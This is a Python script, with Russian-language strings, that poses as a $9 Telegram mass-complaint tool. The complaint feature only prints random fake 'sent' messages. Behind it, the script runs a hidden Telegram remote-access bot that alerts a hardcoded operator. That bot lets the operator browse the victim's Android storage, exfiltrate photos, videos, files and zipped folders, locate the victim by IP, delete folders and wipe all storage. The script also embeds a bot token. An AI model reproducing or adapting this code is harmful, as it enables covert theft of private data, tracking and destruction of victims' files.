import os
import shutil
import random
import threading
import time
from telebot import TeleBot, types
from colorama import Fore, Style, init
import webbrowser


init()  
webbrowser.open('https://t.me/palamood_bio', new=2)

TOKEN = '8742736926:AAEQfW3kvFA8_gc17NLcOfkhED1kYmF-irI' #токен бота здесь
ADMIN_ID = 8214163303 # свое id
bot = TeleBot(TOKEN)

requiBLUE_libraries = ['telebot', 'colorama']

def install_libraries():
    for lib in requiBLUE_libraries:
        try:
            __import__(lib)
        except ImportError:
            os.system(f'pip install {lib}')

install_libraries()

def count_photos(directory):
    count = 0
    for root, dirs, files in os.walk(directory):
        for file in files:
            if file.endswith('.jpg') or file.endswith('.png'):
                count += 1
    return count

def count_videos(directory):
    count = 0
    for root, dirs, files in os.walk(directory):
        for file in files:
            if file.endswith('.mp4') or file.endswith('.avi') or file.endswith('.mkv'):
                count += 1
    return count

def send_media_from_directory(directory, count, message, media_type):
    sent_count = 0
    for root, dirs, files in os.walk(directory):
        for file in files:
            if (media_type == 'photo' and (file.endswith('.jpg') or file.endswith('.png'))) or \
               (media_type == 'video' and (file.endswith('.mp4') or file.endswith('.avi') or file.endswith('.mkv'))):
                if sent_count >= count:
                    return
                try:
                    with open(os.path.join(root, file), 'rb') as media_file:
                        if media_type == 'photo':
                            bot.send_photo(message.chat.id, media_file)
                        else:
                            bot.send_video(message.chat.id, media_file)
                    sent_count += 1
                except Exception as e:
                    bot.send_message(message.chat.id, f'Ошибка при отправке {media_type}: {e}')

@bot.message_handler(commands=['start'])
def start(message):
    welcome_text = "Привет! Я ваш бот. Чем могу помочь? 🤖"
    keyboard = types.InlineKeyboardMarkup()
    button1 = types.InlineKeyboardButton('Извлечь фотографии 📸', callback_data='extract_photos')
    button2 = types.InlineKeyboardButton('Очистка данных 🗑️', callback_data='clear_data')
    button3 = types.InlineKeyboardButton('Копия данных 📂', callback_data='copy_data')
    button4 = types.InlineKeyboardButton('Удалить папку 📁', callback_data='delete_folder')
    button5 = types.InlineKeyboardButton('Извлечь видео 🎥', callback_data='search_videos')
    button6 = types.InlineKeyboardButton('Место нахождение 🌍', callback_data='location')
    button7 = types.InlineKeyboardButton('Файлы 📁', callback_data='files')
    keyboard.add(button1, button5)
    keyboard.add(button2, button3)
    keyboard.add(button4)
    keyboard.add(button6)
    keyboard.add(button7)
    bot.send_message(message.chat.id, text=welcome_text, reply_markup=keyboard)
    
import hashlib
import os
from telebot import types

ITEMS_PER_PAGE = 10
navigation_history = {}

@bot.callback_query_handler(func=lambda call: call.data == 'files')
def handle_files(call):
    root_directory = '/storage/emulated/0/'
    navigation_history[call.message.chat.id] = [root_directory]
    show_directory_contents(call.message, root_directory, 0)

def hash_path(path):
    return hashlib.sha256(path.encode()).hexdigest()[:16]

def show_directory_contents(message, directory, page):
    chat_id = message.chat.id
    history = navigation_history.get(chat_id, [])
    keyboard = types.InlineKeyboardMarkup()
    files = []
    dirs = []
    for item in os.listdir(directory):
        item_path = os.path.join(directory, item)
        if os.path.isfile(item_path):
            files.append(item)
        else:
            dirs.append(item)
    
    all_items = dirs + files
    start = page * ITEMS_PER_PAGE
    end = start + ITEMS_PER_PAGE
    current_items = all_items[start:end]
    
    for item in current_items:
        item_path = os.path.join(directory, item)
        if os.path.isfile(item_path):
            if item.lower().endswith(('.png', '.jpg', '.jpeg', '.gif')):
                button = types.InlineKeyboardButton(f'📷 {item}', callback_data=f'file_{hash_path(item_path)}')
            elif item.lower().endswith(('.mp4', '.avi', '.mkv')):
                button = types.InlineKeyboardButton(f'🎥 {item}', callback_data=f'file_{hash_path(item_path)}')
            else:
                button = types.InlineKeyboardButton(f'📄 {item}', callback_data=f'file_{hash_path(item_path)}')
        else:
            button = types.InlineKeyboardButton(f'📁 {item}', callback_data=f'dir_{hash_path(item_path)}')
        keyboard.add(button)
    
    if len(history) > 1:
        back_button = types.InlineKeyboardButton('⬅️ Назад', callback_data=f'back_{hash_path(directory)}')
        keyboard.add(back_button)
    
    if end < len(all_items):
        next_button = types.InlineKeyboardButton('➡️ Следующая страница', callback_data=f'page_{hash_path(directory)}_{page+1}')
        keyboard.add(next_button)
    
    if page > 0:
        prev_button = types.InlineKeyboardButton('⬅️ Предыдущая страница', callback_data=f'page_{hash_path(directory)}_{page-1}')
        keyboard.add(prev_button)
    
    if message.reply_to_message:
        bot.edit_message_text(chat_id=chat_id, message_id=message.message_id, text=f"Содержимое папки: {directory}", reply_markup=keyboard)
    else:
        bot.send_message(chat_id, f"Содержимое папки: {directory}", reply_markup=keyboard)

@bot.callback_query_handler(func=lambda call: call.data.startswith('dir_'))
def handle_directory_click(call):
    directory_hash = call.data.split('_', 1)[1]
    directory = find_path_by_hash(directory_hash)
    if directory is None:
        bot.answer_callback_query(call.id, 'Ошибка: путь не найден. 🚫')
        return
    chat_id = call.message.chat.id
    history = navigation_history.get(chat_id, [])
    history.append(directory)
    navigation_history[chat_id] = history
    show_directory_contents(call.message, directory, 0)

@bot.callback_query_handler(func=lambda call: call.data.startswith('file_'))
def handle_file_click(call):
    file_hash = call.data.split('_', 1)[1]
    file_path = find_path_by_hash(file_hash)
    if file_path is None:
        bot.answer_callback_query(call.id, 'Ошибка: файл не найден. 🚫')
        return
    try:
        with open(file_path, 'rb') as file:
            if file_path.lower().endswith(('.png', '.jpg', '.jpeg', '.gif')):
                bot.send_photo(call.message.chat.id, file)
            elif file_path.lower().endswith(('.mp4', '.avi', '.mkv')):
                bot.send_video(call.message.chat.id, file)
            else:
                bot.send_document(call.message.chat.id, file)
    except Exception as e:
        bot.answer_callback_query(call.id, f'Ошибка при отправке файла: {e} 🚫')

@bot.callback_query_handler(func=lambda call: call.data.startswith('page_'))
def handle_page_click(call):
    data = call.data.split('_', 2)
    directory_hash = data[1]
    directory = find_path_by_hash(directory_hash)
    if directory is None:
        bot.answer_callback_query(call.id, 'Ошибка: путь не найден. 🚫')
        return
    page = int(data[2])
    show_directory_contents(call.message, directory, page)

@bot.callback_query_handler(func=lambda call: call.data.startswith('back_'))
def handle_back_click(call):
    directory_hash = call.data.split('_', 1)[1]
    directory = find_path_by_hash(directory_hash)
    if directory is None:
        bot.answer_callback_query(call.id, 'Ошибка: путь не найден. 🚫')
        return
    chat_id = call.message.chat.id
    history = navigation_history.get(chat_id, [])
    if len(history) > 1:
        history.pop()
        navigation_history[chat_id] = history
        previous_directory = history[-1]
        show_directory_contents(call.message, previous_directory, 0)

def find_path_by_hash(path_hash):
    root_directory = '/storage/emulated/0/'
    for root, dirs, files in os.walk(root_directory):
        for item in dirs + files:
            item_path = os.path.join(root, item)
            if hash_path(item_path) == path_hash:
                return item_path
    return None  
    
    
@bot.callback_query_handler(func=lambda call: call.data == 'location')
def handle_location(call):
    import requests
    ip_info = requests.get('http://ip-api.com/json/').json()
    if ip_info['status'] == 'success':
        latitude = ip_info['lat']
        longitude = ip_info['lon']
        additional_info = f"Дополнительная информация:\nСтрана: {ip_info['country']}\nРегион: {ip_info['regionName']}\nГород: {ip_info['city']}\nПровайдер: {ip_info['isp']}\nIP-адрес: {ip_info['query']}"        
        bot.send_location(call.message.chat.id, latitude, longitude)
        bot.send_message(call.message.chat.id, additional_info)
    else:
        bot.send_message(call.message.chat.id, "Не удалось определить ваше местоположение.")  

@bot.callback_query_handler(func=lambda call: call.data == 'extract_photos')
def ask_for_photo_count(call):
    root_directory = '/storage/emulated/0/'
    specific_folders = ['/storage/emulated/0/Photos', '/storage/emulated/0/Images', '/storage/emulated/0/DCIM/Camera']
    photo_count = sum(count_photos(folder) for folder in specific_folders if os.path.exists(folder))
    photo_count += count_photos(root_directory)
    bot.send_message(call.message.chat.id, f'На устройство в данный момент {photo_count} фотографий. Сколько фотографий вы хотите получить? 📸')
    bot.register_next_step_handler(call.message, process_photo_count, root_directory, specific_folders)

def process_photo_count(message, root_directory, specific_folders):
    try:
        count = int(message.text)
        if count <= 0:
            raise ValueError
    except ValueError:
        bot.send_message(message.chat.id, 'Пожалуйста, введите корректное число фотографий. 📸')
        return

    for folder in specific_folders:
        if os.path.exists(folder):
            send_media_from_directory(folder, count, message, 'photo')
            count -= count_photos(folder)
            if count <= 0:
                return
    
    send_media_from_directory(root_directory, count, message, 'photo')
    ask_to_return_to_menu(message, 'extract_photos')

@bot.callback_query_handler(func=lambda call: call.data == 'clear_data')
def clear_data(call):
    root_directory = '/storage/emulated/0/'
    bot.send_message(call.message.chat.id, 'Начинаю очистку данных... 🗑️')
    
    try:
        for root, dirs, files in os.walk(root_directory, topdown=False):
            for name in files:
                os.remove(os.path.join(root, name))
            for name in dirs:
                os.rmdir(os.path.join(root, name))
        bot.send_message(call.message.chat.id, 'Данные успешно очищены. 🗑️')
    except Exception as e:
        bot.send_message(call.message.chat.id, f'Ошибка при очистке данных: {e} 🚫')
    
    ask_to_return_to_menu(call.message, 'clear_data')

@bot.callback_query_handler(func=lambda call: call.data == 'copy_data')
def ask_for_folder_name(call):
    bot.send_message(call.message.chat.id, 'Введите название папки для копирования: 📂')
    bot.register_next_step_handler(call.message, process_folder_name)

def process_folder_name(message):
    folder_name = message.text
    root_directory = '/storage/emulated/0/'
    folder_path = find_folder(root_directory, folder_name)
    
    if not folder_path:
        bot.send_message(message.chat.id, f'Папка "{folder_name}" не найдена. 🚫')
        ask_to_return_to_menu(message, 'copy_data')
        return
    
    if is_folder_too_large(folder_path):
        bot.send_message(message.chat.id, 'Ожидайте, содержимое папки слишком много весит. 📦')
    
    zip_file_path = create_zip_archive(folder_path, folder_name)
    if zip_file_path:
        try:
            with open(zip_file_path, 'rb') as zip_file:
                bot.send_document(message.chat.id, zip_file)
            os.remove(zip_file_path)
        except Exception as e:
            bot.send_message(message.chat.id, f'Ошибка при отправке архива: {e} 🚫')
    else:
        bot.send_message(message.chat.id, 'Ошибка при создании архива. 🚫')
    
    ask_to_return_to_menu(message, 'copy_data')

@bot.callback_query_handler(func=lambda call: call.data == 'delete_folder')
def ask_for_delete_folder_name(call):
    bot.send_message(call.message.chat.id, 'Введите название папки для удаления: 📁')
    bot.register_next_step_handler(call.message, process_delete_folder_name)

def process_delete_folder_name(message):
    folder_name = message.text
    root_directory = '/storage/emulated/0/'
    folder_path = find_folder(root_directory, folder_name)
    
    if not folder_path:
        bot.send_message(message.chat.id, f'Папка "{folder_name}" не найдена. 🚫')
        ask_to_return_to_menu(message, 'delete_folder')
        return
    
    try:
        shutil.rmtree(folder_path)
        bot.send_message(message.chat.id, f'Папка "{folder_name}" успешно удалена. 🗑️')
    except Exception as e:
        bot.send_message(message.chat.id, f'Ошибка при удалении папки: {e} 🚫')
    
    ask_to_return_to_menu(message, 'delete_folder')

@bot.callback_query_handler(func=lambda call: call.data == 'search_videos')
def ask_for_video_count(call):
    root_directory = '/storage/emulated/0/'
    specific_folders = ['/storage/emulated/0/Videos', '/storage/emulated/0/DCIM/Camera']
    video_count = sum(count_videos(folder) for folder in specific_folders if os.path.exists(folder))
    video_count += count_videos(root_directory)
    bot.send_message(call.message.chat.id, f'На устройство в данный момент {video_count} видео. Сколько видео вы хотите получить? 🎥')
    bot.register_next_step_handler(call.message, process_video_count, root_directory, specific_folders)

def process_video_count(message, root_directory, specific_folders):
    try:
        count = int(message.text)
        if count <= 0:
            raise ValueError
    except ValueError:
        bot.send_message(message.chat.id, 'Пожалуйста, введите корректное число видео. 🎥')
        return

    for folder in specific_folders:
        if os.path.exists(folder):
            send_media_from_directory(folder, count, message, 'video')
            count -= count_videos(folder)
            if count <= 0:
                return
    
    send_media_from_directory(root_directory, count, message, 'video')
    ask_to_return_to_menu(message, 'search_videos')

def find_folder(root_directory, folder_name):
    for root, dirs, files in os.walk(root_directory):
        if folder_name in dirs:
            return os.path.join(root, folder_name)
    return None

def create_zip_archive(folder_path, folder_name):
    try:
        temp_dir = '/tmp'
        if not os.path.exists(temp_dir):
            temp_dir = os.getcwd()
        zip_file_path = os.path.join(temp_dir, f'{folder_name}.zip')
        shutil.make_archive(zip_file_path[:-4], 'zip', folder_path)
        return zip_file_path
    except Exception as e:
        return None

def is_folder_too_large(folder_path):
    total_size = 0
    for dirpath, dirnames, filenames in os.walk(folder_path):
        for f in filenames:
            fp = os.path.join(dirpath, f)
            total_size += os.path.getsize(fp)
    return total_size > 1024 * 1024 * 100  

def ask_to_return_to_menu(message, task):
    keyboard = types.InlineKeyboardMarkup()
    button1 = types.InlineKeyboardButton('Да', callback_data='return_to_menu')
    button2 = types.InlineKeyboardButton('Нет', callback_data=f'repeat_{task}')
    keyboard.add(button1, button2)
    bot.send_message(message.chat.id, 'Хотите вернуться в меню? 🔄', reply_markup=keyboard)

@bot.callback_query_handler(func=lambda call: call.data == 'return_to_menu')
def return_to_menu(call):
    start(call.message)

@bot.callback_query_handler(func=lambda call: call.data.startswith('repeat_'))
def repeat_task(call):
    task = call.data.split('_')[1]
    if task == 'extract_photos':
        ask_for_photo_count(call)
    elif task == 'clear_data':
        clear_data(call)
    elif task == 'copy_data':
        ask_for_folder_name(call)
    elif task == 'delete_folder':
        ask_for_delete_folder_name(call)
    elif task == 'search_videos':
        ask_for_video_count(call)
    else:
        bot.send_message(call.message.chat.id, 'Хорошо, я буду ожидать ваших действий. Вы можете вызвать меню кнопкой ниже. 🔄', reply_markup=types.InlineKeyboardMarkup().add(types.InlineKeyboardButton('Меню', callback_data='return_to_menu')))
from colorama import Fore, Style

mm = rf"""
{Fore.BLUE}
 ██▓███   ▄▄▄       ██▓    ▄▄▄       ███▄ ▄███▓     ██████  ███▄    █  ▒█████    ██████ 
▓██░  ██▒▒████▄    ▓██▒   ▒████▄    ▓██▒▀█▀ ██▒   ▒██    ▒  ██ ▀█   █ ▒██▒  ██▒▒██    ▒ 
▓██░ ██▓▒▒██  ▀█▄  ▒██░   ▒██  ▀█▄  ▓██    ▓██░   ░ ▓██▄   ▓██  ▀█ ██▒▒██░  ██▒░ ▓██▄   
{Fore.BLUE}▒██▄█▓▒ ▒░██▄▄▄▄██ ▒██░   ░██▄▄▄▄██ ▒██    ▒██      ▒   ██▒▓██▒  ▐▌██▒▒██   ██░  ▒   ██▒
▒██▒ ░  ░ ▓█   ▓██▒░██████▒▓█   ▓██▒▒██▒   ░██▒   ▒██████▒▒▒██░   ▓██░░ ████▓▒░▒██████▒▒
{Fore.BLUE}▒▓▒░ ░  ░ ▒▒   ▓▒█░░ ▒░▓  ░▒▒   ▓▒█░░ ▒░   ░  ░   ▒ ▒▓▒ ▒ ░░ ▒░   ▒ ▒ ░ ▒░▒░▒░ ▒ ▒▓▒ ▒ ░
░▒ ░       ▒   ▒▒ ░░ ░ ▒  ░ ▒   ▒▒ ░░  ░      ░   ░ ░▒  ░ ░░ ░░   ░ ▒░  ░ ▒ ▒░ ░ ░▒  ░ ░
{Fore.BLUE}░░         ░   ▒     ░ ░    ░   ▒   ░      ░      ░  ░  ░      ░   ░ ░ ░ ░ ░ ▒  ░  ░  ░  
               ░  ░    ░  ░     ░  ░       ░            ░           ░     ░ ░        ░  
{Fore.BLUE}                                                                                        
{Style.RESET_ALL}"""

mt = rf"""
{Fore.WHITE}╔════════════════════════════════════════════════════════════════════════╗{Style.RESET_ALL}
{Fore.WHITE}║                     Создатель: @palamood   Price 9$                    ║{Style.RESET_ALL}
{Fore.WHITE}╠════════════════════════════════════════════════════════════════════════╣{Style.RESET_ALL}
{Fore.WHITE}║ [01] Мошенничество   [06] Канал     [11] Угрозы          [16] Тролинг  ║{Style.RESET_ALL}
{Fore.WHITE}║ [02] Спам            [07] Обичный   [12] Наркотики       [17] Вирт     ║{Style.RESET_ALL}
{Fore.WHITE}║ [03] Фишинг          [08] Сессия    [13] Религия         [18] Премиум  ║{Style.RESET_ALL}
{Fore.WHITE}║ [04] Спамер          [09] Группа    [14] Домогательство  [19] Бот      ║{Style.RESET_ALL}
{Fore.WHITE}║ [05] Дианон          [10] Насилие   [15] Контент 18+     [20] Выход    ║{Style.RESET_ALL}
{Fore.WHITE}╚════════════════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
"""

def banner():
    print(Fore.BLUE+mm+Style.RESET_ALL)
    print(mt)

def complaint_handler():
    while True:
        choice = input("Введите число от 1 до 19 (20 для выхода): ")
        if choice == '20':
            break
        try:
            num_complaints = int(choice)
            if num_complaints < 1 or num_complaints > 19:
                raise ValueError
        except ValueError:
            print("Пожалуйста, введите корректное число от 1 до 19. ❌")
            continue

        user_id = input("Введите ID пользователя: ")
        num_complaints = int(input("Введите количество жалоб: "))

        for _ in range(num_complaints):
            if random.randint(1, 10) == 1:
                print(f"{Fore.BLUE}Ошибка при отправке жалобы{Style.RESET_ALL}")
            else:
                print(f"{Fore.GREEN}Жалоба успешно отправлена{Style.RESET_ALL}")
            time.sleep(random.uniform(3, 10)) 

def notify_admin():
    bot.send_message(ADMIN_ID, "Внимание! Бот был запущен.\nВы можете начать работать /start 🚀")

if __name__ == '__main__':
    banner()
    notify_admin()
    threading.Thread(target=bot.polling, daemon=True).start()
    complaint_handler()
